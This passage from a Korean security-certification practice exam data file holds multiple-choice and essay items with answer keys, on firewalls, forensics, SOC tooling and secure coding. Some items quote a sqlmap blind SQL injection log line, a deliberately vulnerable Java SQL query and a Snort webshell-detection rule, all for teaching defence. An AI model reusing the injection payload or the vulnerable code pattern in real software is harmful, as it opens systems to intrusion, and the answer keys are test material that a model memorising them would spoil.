      "explanation": "[정답: strings]\nstrings 명령어는 실행 바이너리나 코어 덤프 파일에서 연속된 4글자 이상의 출력 가능한 텍스트 문자열을 추출하여 C2 도메인, IP, 오류 메시지 등을 신속히 파악할 수 있게 합니다.",
      "type": "short"
    },
    {
      "id": "prac_r3_q12",
      "exam": 3,
      "exam_name": "3회 실기 단답형 최신 기출 족보",
      "subject_id": 0,
      "subject_name": "실기 단답형",
      "prompt": "iptables 명령어에서 외부 인터페이스(eth0)로 들어오는 패킷 중 목적지 포트가 22번(SSH)인 TCP 패킷을 허용하는 규칙을 INPUT 체인의 맨 첫 번째(1번) 줄에 삽입하기 위한 옵션은 무엇인가?",
      "choices": [
        "-D INPUT 1 -i eth0 -p tcp --dport 22 -j ACCEPT",
        "-N INPUT 1 -i eth0 -p tcp --dport 22 -j ACCEPT",
        "-R INPUT 1 -i eth0 -p tcp --dport 22 -j ACCEPT",
        "-I INPUT 1 -i eth0 -p tcp --dport 22 -j ACCEPT",
        "-A INPUT -i eth0 -p tcp --dport 22 -j ACCEPT"
      ],
      "answer": 4,
      "explanation": "[정답: -I (Insert)]\n-A(Append)는 체인의 맨 끝에 규칙을 추가하지만, -I(Insert)는 특정 행 번호(-I INPUT 1)에 규칙을 우선순위 최상단으로 삽입할 때 사용합니다.",
      "type": "short"
    },
    {
      "id": "prac_r3_q13",
      "exam": 3,
      "exam_name": "3회 실기 단답형 최신 기출 족보",
      "subject_id": 0,
      "subject_name": "실기 단답형",
      "prompt": "전자금융감독규정상 금융회사 및 전자금융업자가 정보보호 예산으로 편성해야 하는 최소 비율 기준(총 IT 예산 대비)으로 올바른 것은?",
      "choices": [
        "총 IT 예산의 3% 이상",
        "총 IT 예산의 10% 이상",
        "총 IT 예산의 5% 이상",
        "총 예산의 1% 이상",
        "총 IT 예산의 100분의 7 이상"
      ],
      "answer": 5,
      "explanation": "[정답: 7% 이상]\n전자금융감독규정 제8조에 따라 금융회사는 총 IT 인력의 5% 이상을 정보보호 전담인력으로 확보하고, 총 IT 예산의 7% 이상을 정보보호 예산으로 편성하도록 권고 및 규정하고 있습니다.",
      "type": "short"
    },
    {
      "id": "prac_r3_q14",
      "exam": 3,
      "exam_name": "3회 실기 단답형 최신 기출 족보",
      "subject_id": 0,
      "subject_name": "실기 단답형",
      "prompt": "개인정보 안전성 확보조치 기준에 따라 개인정보처리시스템에 관리자가 접속할 때 아이디와 비밀번호 외에 추가로 적용해야 하는 인증 방식은 무엇인가?",
      "choices": [
        "MAC 주소 필터링",
        "인증서 비밀번호 단독",
        "안전한 다중인증",
        "IP 주소 화이트리스트 단독",
        "생체인증 단독"
      ],
      "answer": 3,
      "explanation": "[정답: 다중인증 (2차 인증 / Multi-Factor Authentication)]\n안전성 확보조치 기준에 따라 관리자 페이지 및 개인정보처리시스템에 외부 또는 내부에서 접속 시 패스워드 외에 OTP, 보안토큰 등 다중인증을 의무 적용해야 합니다.",
      "type": "short"
    },
    {
      "id": "prac_r3_q15",
      "exam": 3,
      "exam_name": "3회 실기 단답형 최신 기출 족보",
      "subject_id": 0,
      "subject_name": "실기 단답형",
      "prompt": "NIST SP 800-63B 디지털 신원 가이드라인에서 패스워드 정책에 대해 권고한 내용 중 기존 전통적 정책과 달라진 대표적인 변경점은 무엇인가?",
      "choices": [
        "특수문자 3종 이상을 강제로 조합하도록 유지",
        "30일마다 패스워드 변경을 의무화",
        "주기적 강제 변경 폐지 권고, 유출 패스워드 사전 대조 의무화",
        "패스워드 길이를 최소 6자리로 단축하도록 권고",
        "패스워드 힌트를 필수로 제공하도록 권고"
      ],
      "answer": 3,
      "explanation": "[정답: 주기적 강제 변경 폐지 및 유출 패스워드 사전 대조]\nNIST 가이드라인은 사용자가 패스워드를 억지로 변경하면서 패턴을 단순화하는 부작용을 막기 위해 주기적 강제 변경을 폐지하고, 최소 8자 이상(권장 12자 이상) 및 기유출 데이터베이스 대조를 권고합니다.",
      "type": "short"
    },
    {
      "id": "prac_r3_q16",
      "exam": 3,
      "exam_name": "3회 실기 단답형 최신 기출 족보",
      "subject_id": 0,
      "subject_name": "실기 단답형",
      "prompt": "사이버 킬체인(Cyber Kill Chain) 7단계 모델 중 공격자가 시스템 침투 후 내부 정찰 및 다른 시스템으로 권한을 확대해 나가는 횡적 이동(Lateral Movement)의 기반이 되는 단계는?",
      "choices": [
        "Command & Control 및 Actions on Objectives",
        "Reconnaissance (정찰) 단계로, 침투 전 정보 수집",
        "Delivery (전달) 단계로, 악성코드 전달",
        "Exploitation (취약점 공격) 단계",
        "Weaponization (무기화) 단계로, 공격 도구 제작"
      ],
      "answer": 1,
      "explanation": "[정답: Command & Control (C2)]\n악성코드가 설치(Installation)된 후 C2 채널을 확립하여 공격자의 원격 명령을 수신하고, 이를 통해 내부 침투 심화 및 목적 달성(Actions on Objectives) 단계로 진입합니다.",
      "type": "short"
    },
    {
      "id": "prac_r3_q17",
      "exam": 3,
      "exam_name": "3회 실기 단답형 최신 기출 족보",
      "subject_id": 0,
      "subject_name": "실기 단답형",
      "prompt": "MITRE 사에서 실제 해커 조직의 사이버 공격 전술(Tactics)과 기술(Techniques), 그리고 공통 지식베이스를 체계화한 프레임워크의 명칭은 무엇인가?",
      "choices": [
        "MITRE ATT&CK",
        "CIS Controls",
        "ISO 27001",
        "OWASP Top 10",
        "NIST CSF"
      ],
      "answer": 1,
      "explanation": "[정답: MITRE ATT&CK (Adversarial Tactics, Techniques, and Common Knowledge)]\n공격자의 생애주기 전반에 걸친 세부 공격 기술을 매트릭스 형태로 분류하여 침해 탐지 및 모의훈련에 널리 활용되는 글로벌 프레임워크입니다.",
      "type": "short"
    },
    {
      "id": "prac_r3_q18",
      "exam": 3,
      "exam_name": "3회 실기 단답형 최신 기출 족보",
      "subject_id": 0,
      "subject_name": "실기 단답형",
      "prompt": "리눅스 시스템에서 관리자가 시스템의 감사 규칙(Audit Rules)을 설정하여 특정 시스템 콜이나 중요 파일(/etc/passwd 등)에 대한 접근 시도를 실시간 감사 로그에 기록하도록 통제하는 도구는?",
      "choices": [
        "systemctl",
        "iptables",
        "sysctl",
        "auditctl",
        "logrotate"
      ],
      "answer": 4,
      "explanation": "[정답: auditctl]\nauditctl 명령어를 사용하여 리눅스 커널 감사 시스템(auditd)에 감시 규칙(-w /etc/passwd -p wa -k passwd_change)을 등록함으로써 주요 파일 변경을 실시간 감적 추적합니다.",
      "type": "short"
    },
    {
      "id": "prac_r3_q19",
      "exam": 3,
      "exam_name": "3회 실기 단답형 최신 기출 족보",
      "subject_id": 0,
      "subject_name": "실기 단답형",
      "prompt": "보안관제 센터(SOC)에서 이종 보안 솔루션의 경보를 자동 수집·분석하고, 플레이북(Playbook)에 따라 사전 정의된 대응 절차를 사람의 개입 없이 또는 최소한의 개입으로 자동 실행하는 기술은?",
      "choices": [
        "EDR",
        "NDR",
        "XDR",
        "SIEM",
        "SOAR"
      ],
      "answer": 5,
      "explanation": "[정답: SOAR]\nSIEM이 로그 수집 및 상관분석에 초점을 맞춘다면, SOAR은 워크플로우 오케스트레이션과 플레이북 기반 자동화 대응을 결합하여 침해사고 대응 속도를 획기적으로 단축합니다.",
      "type": "short"
    },
    {
      "id": "prac_r3_q20",
      "exam": 3,
      "exam_name": "3회 실기 단답형 최신 기출 족보",
      "subject_id": 0,
      "subject_name": "실기 단답형",
      "prompt": "단말기(엔드포인트)에서 발생하는 프로세스 동작, 네트워크 연결, 파일 변경 등을 행위 기반으로 실시간 모니터링하고 악성 행위 탐지 시 즉시 프로세스를 격리하는 보안 기술은?",
      "choices": [
        "EPP 단독 (설치형 백신)",
        "EDR (엔드포인트 탐지·대응)",
        "방화벽 (네트워크 접근 차단)",
        "기존 시그니처 백신(AV)",
        "DLP (데이터 유출 방지)"
      ],
      "answer": 2,
      "explanation": "[정답: EDR]\nEDR은 엔드포인트의 모든 활동을 상세히 추적 및 기록하여 파일리스(Fileless) 공격, 랜섬웨어 및 알려지지 않은 제로데이 공격을 탐지하고 분석 및 대응 기능을 제공합니다.",
      "type": "short"
    },
    {
      "id": "prac_r3_q21",
      "exam": 3,
      "exam_name": "3회 실기 단답형 최신 기출 족보",
      "subject_id": 0,
      "subject_name": "실기 단답형",
      "prompt": "네트워크 장비의 포트 미러링(Port Mirroring) 기능 중 시스코(Cisco) 스위치에서 특정 포트나 VLAN의 송수신 패킷을 분석 장비가 연결된 다른 포트로 복제하여 전송하는 기능의 명칭은?",
      "choices": [
        "HSRP",
        "SPAN",
        "VTP",
        "RSPAN",
        "CDP"
      ],
      "answer": 2,
      "explanation": "[정답: SPAN (Switch Port Analyzer)]\nSPAN은 로컬 스위치의 포트나 VLAN 트래픽을 IDS, 패킷 분석기(Wireshark)가 물려 있는 모니터링 포트로 그대로 복사(Mirroring)해 주는 기술입니다.",
      "type": "short"
    },
    {
      "id": "prac_r3_q22",
      "exam": 3,
      "exam_name": "3회 실기 단답형 최신 기출 족보",
      "subject_id": 0,
      "subject_name": "실기 단답형",
      "prompt": "윈도우 시스템에서 침해사고 조사 시 메모리 상주 프로세스나 드라이버 분석을 위해 커널 크래시 덤프나 라이브 RAM 메모리를 추출할 때 사용하는 대표적인 오픈소스 메모리 분석 프레임워크는?",
      "choices": [
        "EnCase",
        "Wireshark",
        "Volatility",
        "Autopsy",
        "FTK Imager"
      ],
      "answer": 3,
      "explanation": "[정답: Volatility]\nVolatility는 리눅스, 윈도우, 맥의 물리 RAM 덤프 이미지를 파싱하여 실행 중이던 프로세스 트리(pslist), 활성 네트워크 연결(netscan), 인젝트된 셸코드(malfind) 등을 정밀 분석하는 대표적 도구입니다.",
      "type": "short"
    },
    {
      "id": "prac_r3_q23",
      "exam": 3,
      "exam_name": "3회 실기 단답형 최신 기출 족보",
      "subject_id": 0,
      "subject_name": "실기 단답형",
      "prompt": "소프트웨어 공급망 공격(Supply Chain Attack)을 방어하기 위해 애플리케이션에 포함된 모든 오픈소스 라이브러리, 의존성, 버전 및 라이선스 목록을 기계 판독 가능한 표준 형식으로 기술한 명세서는?",
      "choices": [
        "SBOM",
        "SLA",
        "CVE",
        "CVSS",
        "CWE"
      ],
      "answer": 1,
      "explanation": "[정답: SBOM (Software Bill of Materials)]\nSBOM은 소프트웨어의 부품 명세서로, Log4j 사태와 같은 오픈소스 취약점 발생 시 해당 라이브러리를 사용 중인 자산을 즉시 식별하여 조치할 수 있게 합니다.",
      "type": "short"
    },
    {
      "id": "prac_r3_q24",
      "exam": 3,
      "exam_name": "3회 실기 단답형 최신 기출 족보",
      "subject_id": 0,
      "subject_name": "실기 단답형",
      "prompt": "개인정보 보호법상 개인정보취급자가 개인정보처리시스템에 접근한 접속기록에 반드시 포함되어야 하는 법정 필수 기록 항목 5가지에 해당하지 않는 것은?",
      "choices": [
        "계정(식별자)",
        "접속일시",
        "수행한 업무(조회, 수정, 삭제 등) 및 정보주체 식별정보",
        "취급자의 신용등급",
        "접속지 정보(IP 주소)"
      ],
      "answer": 4,
      "explanation": "[정답: 취급자의 신용등급]\n안전성 확보조치 기준에 따른 필수 항목은 1) 계정(식별자), 2) 접속일시, 3) 접속자 IP 주소, 4) 수행한 업무내역(열람, 수정, 삭제, 출력 등), 5) 처리한 정보주체 식별정보입니다.",
      "type": "short"
    },
    {
      "id": "prac_r3_q25",
      "exam": 3,
      "exam_name": "3회 실기 단답형 최신 기출 족보",
      "subject_id": 0,
      "subject_name": "실기 단답형",
      "prompt": "제로 트러스트(Zero Trust) 보안 아키텍처의 3대 핵심 기본 원칙 중 '내부 네트워크라 할지라도 결코 신뢰하지 않고 모든 접근을 엄격히 검증'하는 원칙을 나타내는 표어는?",
      "choices": [
        "Defense in Depth 단독",
        "Fail-Safe",
        "Trust but Verify",
        "Never Trust, Always Verify",
        "Security by Obscurity"
      ],
      "answer": 4,
      "explanation": "[정답: Never Trust, Always Verify]\n경계선 보안 모델을 탈피하여 모든 사용자, 기기, 세션을 잠재적 위협으로 간주하고 세분화된 인증·인가 및 지속적 모니터링을 수행하는 제로 트러스트의 대원칙입니다.",
      "type": "short"
    },
    {
      "id": "prac_r4_q1",
      "exam": 4,
      "exam_name": "4회 실무 침해사고 분석 및 시큐어코딩",
      "subject_id": 0,
      "subject_name": "실기 서술·실무",
      "prompt": "[로그 분석] 다음 Apache 웹서버 access.log의 1개 라인을 보고 공격자가 시도한 웹 취약점 공격의 명칭과 공격 목적, 그리고 방어 대책을 기술하시오.\n\n로그: 192.168.10.55 - - [13/Nov/2026:14:22:01 +0900] \"GET /board/view.jsp?idx=10%20AND%20ASCII(SUBSTRING((SELECT%20user()%29,1,1)%29%3E100 HTTP/1.1\" 200 4520 \"-\" \"sqlmap/1.6#stable\"",
      "choices": [
        "File Upload",
        "CSRF 공격",
        "XSS 공격",
        "SQL Injection",
        "Path Traversal"
      ],
      "answer": 4,
      "explanation": "[실무 모범답안]\n1. 공격 유형: Blind SQL Injection (참/거짓 조건 기반 불린 블라인드 인젝션)\n2. 공격 목적: SUBSTRING, ASCII 함수를 이용하여 DB 시스템의 현재 사용자명(user()) 1글자씩 바이트 단위로 참/거짓 응답을 대조해 데이터베이스 기밀 정보를 무차별 추출하려는 시도(User-Agent에 sqlmap 도구 흔적 존재).\n3. 방어 대책: SQL 쿼리 작성 시 파라미터가 쿼리 구조에 영향을 주지 않도록 PreparedStatement(파라미터화된 쿼리)를 필수로 적용하고, 정수형 파라미터(idx)는 Integer.parseInt() 등을 통해 숫자형 유효성 검증을 수행한다.",
      "type": "essay"
    },
    {
      "id": "prac_r4_q2",
      "exam": 4,
      "exam_name": "4회 실무 침해사고 분석 및 시큐어코딩",
      "subject_id": 0,
      "subject_name": "실기 서술·실무",
      "prompt": "[Snort 룰 작성] 사내 네트워크(192.168.1.0/24)의 임의 호스트에서 외부 인터넷으로 TCP 통신을 시도할 때, 패킷 페이로드 내에 'eval(base64_decode' 문자열이 대소문자 구분 없이 포함되어 있는 악성 WebShell 트래픽을 탐지하여 alert을 발생시키는 Snort 룰을 작성하시오. (단, sid는 2000001, rev는 1로 설정)",
      "choices": [
        "pass tcp 192.168.1.0/24 any -> any any (sid:2000001; rev:1;)",
        "log ip any any -> any any (content:\"base64\"; nocase; sid:2000001; rev:1;)",
        "drop tcp any any -> any any (content:\"eval\"; nocase; sid:2000001; rev:1;)",
        "alert tcp 192.168.1.0/24 any -> any any (msg:\"WebShell\"; content:\"eval(base64_decode\"; nocase; sid:2000001;)",
        "alert udp any any -> any any (content:\"WebShell\"; sid:2000001; rev:1;)"
      ],
      "answer": 4,
      "explanation": "[실무 모범답안]\nalert tcp 192.168.1.0/24 any -> any any (msg:\"WebShell Traffic Detected\"; content:\"eval(base64_decode\"; nocase; sid:2000001; rev:1;)\n- 출발지 IP 대역: 192.168.1.0/24 any\n- 목적지 IP 대역: any any\n- content: 문자열 매칭\n- nocase: 대소문자 무시",
      "type": "essay"
    },
    {
      "id": "prac_r4_q3",
      "exam": 4,
      "exam_name": "4회 실무 침해사고 분석 및 시큐어코딩",
      "subject_id": 0,
      "subject_name": "실기 서술·실무",
      "prompt": "[방화벽 설정] 리눅스 iptables를 이용하여 사내 데이터베이스 서버(192.168.1.50)의 3306번(MySQL) 포트에 대해 오직 애플리케이션 웹서버(192.168.1.10)의 접속만 허용하고, 그 외의 모든 IP에서의 3306 포트 접속은 패킷을 조용히 버리도록(DROP) 정책을 구성하고자 한다. 올바른 2개의 iptables 명령어 조합은?",
      "choices": [
        "1) iptables -A INPUT -p tcp --dport 3306 -j DROP\n2) iptables -A INPUT -p tcp -s 192.168.1.10 -j ACCEPT",
        "1) iptables -P INPUT ACCEPT\n2) iptables -A INPUT -j ACCEPT",
        "1) iptables -I INPUT -p tcp --dport 3306 -j REJECT\n2) iptables -I INPUT -s 192.168.1.10 -j DROP",
        "1) iptables -F INPUT\n2) iptables -A INPUT -p tcp --dport 3306 -j ACCEPT",
        "1) iptables -A INPUT -p tcp -s 192.168.1.10 --dport 3306 -j ACCEPT\n2) iptables -A INPUT -p tcp --dport 3306 -j DROP"
      ],
      "answer": 5,
      "explanation": "[실무 모범답안]\niptables는 순차적으로 룰을 평가하므로,\n1) iptables -A INPUT -p tcp -s 192.168.1.10 --dport 3306 -j ACCEPT (인가 웹서버 허용)\n2) iptables -A INPUT -p tcp --dport 3306 -j DROP (그 외 전면 차단)\n순서대로 등록해야 허용 룰이 먼저 적용된 후 차단 룰에 의해 나머지 접속이 방어됩니다.",
      "type": "essay"
    },
    {
      "id": "prac_r4_q4",
      "exam": 4,
      "exam_name": "4회 실무 침해사고 분석 및 시큐어코딩",
      "subject_id": 0,
      "subject_name": "실기 서술·실무",
      "prompt": "[시큐어코딩 분석] 다음 Java 코드의 보안 취약점 유형과 이를 해결하기 위한 안전한 개선 코드를 기술하시오.\n\n취약 코드:\nString query = \"SELECT * FROM members WHERE user_id = '\" + id + \"' AND user_pw = '\" + pw + \"'\";\nStatement stmt = conn.createStatement();\nResultSet rs = stmt.executeQuery(query);",
      "choices": [
        "취약점: 암호화 미적용 / 개선: AES-256 암호화 적용",
        "취약점: XSS / 개선: 출력 시 HTML 엔티티 인코딩",
        "취약점: Buffer Overflow / 개선: 입력 문자열 길이 제한",
        "취약점: CSRF / 개선: 요청마다 CSRF 토큰 발급",
        "취약점: SQL Injection / 개선: PreparedStatement와 바인딩 사용"
      ],
      "answer": 5,
      "explanation": "[실무 모범답안]\n1. 취약점: SQL Injection (사용자 입력값이 쿼리 문자열에 동적으로 연결되어 쿼리 구조 변조 가능)\n2. 개선 코드:\nString query = \"SELECT * FROM members WHERE user_id = ? AND user_pw = ?\";\nPreparedStatement pstmt = conn.prepareStatement(query);\npstmt.setString(1, id);\npstmt.setString(2, pw);\nResultSet rs = pstmt.executeQuery();",
      "type": "essay"
    },
    {
      "id": "prac_r4_q5",
      "exam": 4,
      "exam_name": "4회 실무 침해사고 분석 및 시큐어코딩",
      "subject_id": 0,
      "subject_name": "실기 서술·실무",
      "prompt": "[시스템 보안 점검] 리눅스 서버에서 root 권한 상승 통로가 될 수 있는 SUID·SGID가 설정된 파일을 전수 점검하려 한다. 점검 명령으로 가장 올바른 것은?",
      "choices": [
        "find / -perm -o+w -type f (전체 쓰기 권한 점검)",
        "find / -nouser -o -nogroup (소유자 없는 파일)",
        "ls -al /etc/passwd (계정 파일 권한 확인)",
        "find / -perm -4000 -o -perm -2000 -type f",
        "chmod -R 755 / (전체 권한 일괄 변경)"
      ],
      "answer": 4,
      "explanation": "SUID는 8진수 4000, SGID는 2000 비트다. 'find / -perm -4000 -o -perm -2000 -type f'로 소유자·그룹 권한으로 실행되는 파일을 전수 식별하고, 표준 유틸리티 외 신규·의심 파일은 패키지 해시 검증 후 권한(예: 755)을 회수한다.",
      "type": "essay"
    },
    {
      "id": "prac_r4_q6",
      "exam": 4,
      "exam_name": "4회 실무 침해사고 분석 및 시큐어코딩",
      "subject_id": 0,
      "subject_name": "실기 서술·실무",
      "prompt": "[웹 보안 설정] Nginx에서 디렉터리 목록(자동 인덱싱) 노출을 막아 내부 파일 정보가 드러나지 않게 하려 한다. server·location 블록에 넣을 설정으로 가장 올바른 것은?",
      "choices": [
        "autoindex on;",
        "index index.html;",
        "try_files $uri $uri/ =404;",
        "add_header X-Frame-Options DENY;",
        "autoindex off;"
      ],
      "answer": 5,
      "explanation": "Nginx는 autoindex가 on이면 디렉터리 요청 시 파일 목록을 그대로 보여 준다. server 또는 location 블록에 'autoindex off;'(기본값)를 명시해 목록 노출을 차단한다. index 지시자는 기본 문서를 지정할 뿐이고, try_files는 파일 존재 여부에 따른 라우팅 처리이며, X-Frame-Options는 클릭재킹 대응 헤더다.",
      "type": "essay"
    },
    {
      "id": "prac_r4_q7",
      "exam": 4,
      "exam_name": "4회 실무 침해사고 분석 및 시큐어코딩",
      "subject_id": 0,
      "subject_name": "실기 서술·실무",
      "prompt": "[침해사고 대응] 리눅스 서버 침해 발생 시 포렌식 관점에서 휘발성 데이터를 수집하기 위해 반드시 지켜야 할 증거 수집 순서(Order of Volatility) 4단계를 기술하시오.",
      "choices": [
        "1. 하드디스크 백업 -> 2. RAM 메모리 -> 3. 시스템 재부팅 -> 4. 로그 분석",
        "1. 레지스터/캐시 -> 2. RAM 메모리 -> 3. 네트워크 활성 소켓 및 연결 상태 -> 4. 디스크 파일시스템 및 백업 미디어",
        "1. 전원 차단 -> 2. 메모리 수집 -> 3. 네트워크 캡처 -> 4. 디스크 이미징",
        "1. 시스템 부팅 -> 2. 백신 검사 -> 3. 임시 파일 삭제 -> 4. 로그 백업",
        "1. 네트워크 케이블 분리 -> 2. 포맷 -> 3. 백업 복구 -> 4. 서비스 재개"
      ],
      "answer": 2,
      "explanation": "[실무 모범답안]\n증거의 휘발성이 높은 순서대로 수집해야 데이터 유실을 방지할 수 있습니다.\n1단계: CPU 레지스터 및 캐시 메모리\n2단계: 물리적 RAM 메모리 (메모리 덤프 확보)\n3단계: 네트워크 연결 상태(netstat, lsof) 및 실행 중인 프로세스(ps)\n4단계: 로컬 비휘발성 저장장치(디스크 이미지 원본 사본 및 타임라인 분석)",
      "type": "essay"
    },
    {
      "id": "prac_r4_q8",
      "exam": 4,
      "exam_name": "4회 실무 침해사고 분석 및 시큐어코딩",
      "subject_id": 0,
      "subject_name": "실기 서술·실무",
      "prompt": "[시큐어코딩] C 언어에서 strcpy, strcat, sprintf 등 경계값(Bound) 검사를 수행하지 않는 안전하지 않은 함수를 대체하여 버퍼 오버플로우를 예방하는 안전한 표준 대체 함수들을 기술하시오.",
      "choices": [
        "printf, puts (출력 함수)",
        "gets, scanf (입력 함수)",
        "memcpy 단독 (길이 미검사)",
        "strcpy_fast, strcat_safe (비표준 함수)",
        "strncpy, strncat, snprintf"
      ],
      "answer": 5,
      "explanation": "[실무 모범답안]\n버퍼 크기를 넘어서는 데이터 복사로 인한 스택 오버플로우를 막기 위해 대상 버퍼의 최대 길이를 명시하는 strncpy, strncat, snprintf 또는 윈도우 환경의 보안 강화 함수(strcpy_s, strcat_s, sprintf_s)를 사용해야 합니다.",
      "type": "essay"
    },
    {
      "id": "prac_r4_q9",
      "exam": 4,
      "exam_name": "4회 실무 침해사고 분석 및 시큐어코딩",
      "subject_id": 0,
      "subject_name": "실기 서술·실무",
      "prompt": "[웹서버 보안 설정] Apache 웹서버(httpd.conf)에서 HTTP 요청 메서드 중 위험한 메서드(TRACE, DELETE, PUT 등)의 실행을 차단하고 오직 GET과 POST 메서드만 허용하기 위한 LimitExcept 설정 구문으로 올바른 것은?",
      "choices": [
        "<Directory \"/var/www/html\">\n<Limit GET POST>\nAllow from all\n</Limit>\n</Directory>",
        "Options -Methods\nTraceEnable on",
        "ServerSignature Off\nServerTokens Prod",
        "<LimitExcept GET POST>\nRequire all denied\n</LimitExcept>",
        "TraceEnable on\nOptions -Indexes"
      ],
      "answer": 4,
      "explanation": "[실무 모범답안]\n<LimitExcept GET POST>\n  Require all denied\n</LimitExcept>\nLimitExcept 지시자를 사용하여 GET과 POST를 제외한 모든 HTTP 메서드(TRACE: XST 공격 유발, PUT/DELETE: 임의 파일 조작)의 실행을 거부(denied) 처리합니다.",
      "type": "essay"
    },
    {
      "id": "prac_r4_q10",
      "exam": 4,
      "exam_name": "4회 실무 침해사고 분석 및 시큐어코딩",
      "subject_id": 0,
      "subject_name": "실기 서술·실무",
      "prompt": "[네트워크 침해 분석] 스위칭 환경에서 공격자가 지속적으로 피해자 PC와 기본 게이트웨이(라우터)에 위조된 ARP 응답(Reply) 패킷을 브로드캐스팅하여 자신의 MAC 주소를 게이트웨이 MAC으로 변조시키는 공격의 명칭과 이를 정적으로 방어하는 명령어를 기술하시오.",
      "choices": [
        "공격: IP Spoofing / 방어: route add",
        "공격: MAC Flooding / 방어: ifconfig down",
        "공격: DNS Spoofing / 방어: nslookup",
        "공격: ICMP Redirect / 방어: ping -t",
        "공격: ARP Spoofing / 방어: arp -s [IP] [정상MAC주소]"
      ],
      "answer": 5,
      "explanation": "[실무 모범답안]\n1. 공격 명칭: ARP Spoofing (ARP 캐시 포이즈닝)\n2. 방어 대책: 클라이언트 및 게이트웨이에서 'arp -s [게이트웨이IP] [정상MAC]' 명령어를 수행하여 ARP 테이블 엔트리를 동적(Dynamic)에서 정적(Static)으로 고정시키거나, 스위치에서 Dynamic ARP Inspection(DAI) 보안 기능을 활성화한다.",
      "type": "essay"
    },
    {
      "id": "prac_r4_q11",
      "exam": 4,
      "exam_name": "4회 실무 침해사고 분석 및 시큐어코딩",
      "subject_id": 0,
      "subject_name": "실기 서술·실무",
      "prompt": "[로그 분석] 리눅스 /var/log/secure 로그에서 다음과 같은 로그가 수천 건 연속 발생했을 때의 공격 유형과 이를 자동으로 방어하기 위한 대표적인 오픈소스 도구는?\n\n로그: Failed password for invalid user admin from 198.51.100.22 port 48210 ssh2",
      "choices": [
        "공격: SSH 무차별 대입 공격 / 방어 도구: fail2ban",
        "공격: 루트킷 침투 / 방어: tripwire",
        "공격: SYN Flooding / 방어: tcpdump",
        "공격: 버퍼 오버플로우 / 방어: gdb",
        "공격: SQL Injection / 방어: mod_security"
      ],
      "answer": 1,
      "explanation": "[실무 모범답안]\n1. 공격 유형: SSH 사전 무차별 대입 공격(Brute Force)\n2. 자동 방어 대책: fail2ban 도구를 설치하여 일정 시간 동안(예: 10분 내 5회 이상) 인증 실패 로그가 탐지되면 iptables 방화벽 규칙을 동적으로 생성하여 해당 공격자 IP를 일정 시간(1시간~영구) 자동 차단한다.",
      "type": "essay"
    },
    {
      "id": "prac_r4_q12",
      "exam": 4,
      "exam_name": "4회 실무 침해사고 분석 및 시큐어코딩",
      "subject_id": 0,
      "subject_name": "실기 서술·실무",
      "prompt": "[시큐어코딩] Java 웹 애플리케이션에서 안전하지 않은 암호학적 난수 생성기를 사용하여 세션 토큰이나 비밀번호 초기화 토큰이 예측되는 취약점을 해결하기 위해 교체해야 하는 안전한 난수 클래스는?",
      "choices": [
        "java.security.SecureRandom",
        "Math.random()",
        "UUID.randomUUID() 단독",
        "System.currentTimeMillis()",
        "java.util.Random"
      ],
      "answer": 1,
      "explanation": "[실무 모범답안]\njava.util.Random이나 Math.random()은 선형 합동 생성기(LCG) 기반의 의사 난수로서 시드 값이 추정되면 다음 난수가 쉽게 예측됩니다. 보안에 민감한 키/토큰 생성 시에는 OS의 엔트로피 풀을 사용하는 암호학적으로 안전한 java.security.SecureRandom 클래스를 사용해야 합니다.",
      "type": "essay"
    },
    {
      "id": "prac_r4_q13",
      "exam": 4,
      "exam_name": "4회 실무 침해사고 분석 및 시큐어코딩",
      "subject_id": 0,
      "subject_name": "실기 서술·실무",
      "prompt": "[포렌식 실무] 증거 수집 과정에서 디지털 증거의 획득, 이송, 보관, 분석, 법정 제출에 이르기까지 증거를 취급한 모든 담당자, 일시, 장소, 행위가 빈틈없이 문서화되어 증명되어야 한다는 법적 원칙은 무엇인가?",
      "choices": [
        "연계보관성의 원칙",
        "신속성의 원칙",
        "무결성의 원칙",
        "재현성의 원칙",
        "정당성의 원칙"
      ],
      "answer": 1,
      "explanation": "[실무 모범답안]\n연계보관성의 원칙(Chain of Custody)은 디지털 증거가 최초 압수 시점부터 법정에 현출될 때까지 위조, 변조, 훼손되지 않았음을 입증하기 위해 증거 취급 이력을 연속적으로 기록하고 증명하는 절차적 원칙입니다.",
      "type": "essay"
    },
    {
      "id": "prac_r4_q14",
      "exam": 4,
      "exam_name": "4회 실무 침해사고 분석 및 시큐어코딩",
      "subject_id": 0,
      "subject_name": "실기 서술·실무",
      "prompt": "[취약점 진단] 오픈 리다이렉트(Open Redirect) 취약점이 발생하는 원인과 이를 악용한 피싱 공격을 예방하기 위한 개발 보안 조치 방안을 기술하시오.",
      "choices": [
        "원인: 쿠키 보안 플래그 미설정 / 대책: HttpOnly·Secure 적용",
        "원인: 패스워드 미암호화 / 대책: 솔트 해시 적용",
        "원인: 불필요 포트 개방 / 대책: 미사용 포트 차단",
        "원인: SQL 쿼리 파라미터 결합 / 대책: PreparedStatement 사용",
        "원인: 입력 URL을 검증 없이 리다이렉트에 사용 / 대책: 허용 도메인 화이트리스트"
      ],
      "answer": 5,
      "explanation": "[실무 모범답안]\n1. 발생 원인: response.sendRedirect(url)과 같이 외부 사용자가 전달한 임의의 URL 파라미터로 무조건 이동시킬 때 발생.\n2. 방어 대책: 이동 가능한 URL을 사전에 정의된 도메인(예: 사내 도메인만 허용)으로 한정하는 엄격한 화이트리스트 검증을 적용하거나, 상대 경로(/index.do)로의 이동만 허용한다.",
      "type": "essay"
    },
    {
      "id": "prac_r4_q15",
      "exam": 4,
      "exam_name": "4회 실무 침해사고 분석 및 시큐어코딩",
      "subject_id": 0,
      "subject_name": "실기 서술·실무",
      "prompt": "[시스템 무결성 점검] 리눅스 환경에서 주요 시스템 바이너리(ls, ps, netstat 등) 및 설정 파일의 해시값(SHA-256)을 사전에 DB로 구축해 두고, 주기적으로 파일 변경 여부를 감시하여 트로이목마 및 루트킷 변조를 탐지하는 호스트 무결성 점검 오픈소스 도구는?",
      "choices": [
        "Tripwire",
        "Nmap",
        "Hydra",
        "John the Ripper",
        "Wireshark"
      ],
      "answer": 1,
      "explanation": "[실무 모범답안]\nTripwire(또는 AIDE)는 무결성 기준 데이터베이스(Baseline DB)를 생성한 후, 파일 크기, 해시값, 권한, 수정 시각 등을 정기적으로 비교하여 악성코드에 의한 파일 변조를 즉시 식별하는 HIDS 도구입니다.",
      "type": "essay"
    },
    {
      "id": "prac_r4_q16",
      "exam": 4,
      "exam_name": "4회 실무 침해사고 분석 및 시큐어코딩",
      "subject_id": 0,
      "subject_name": "실기 서술·실무",
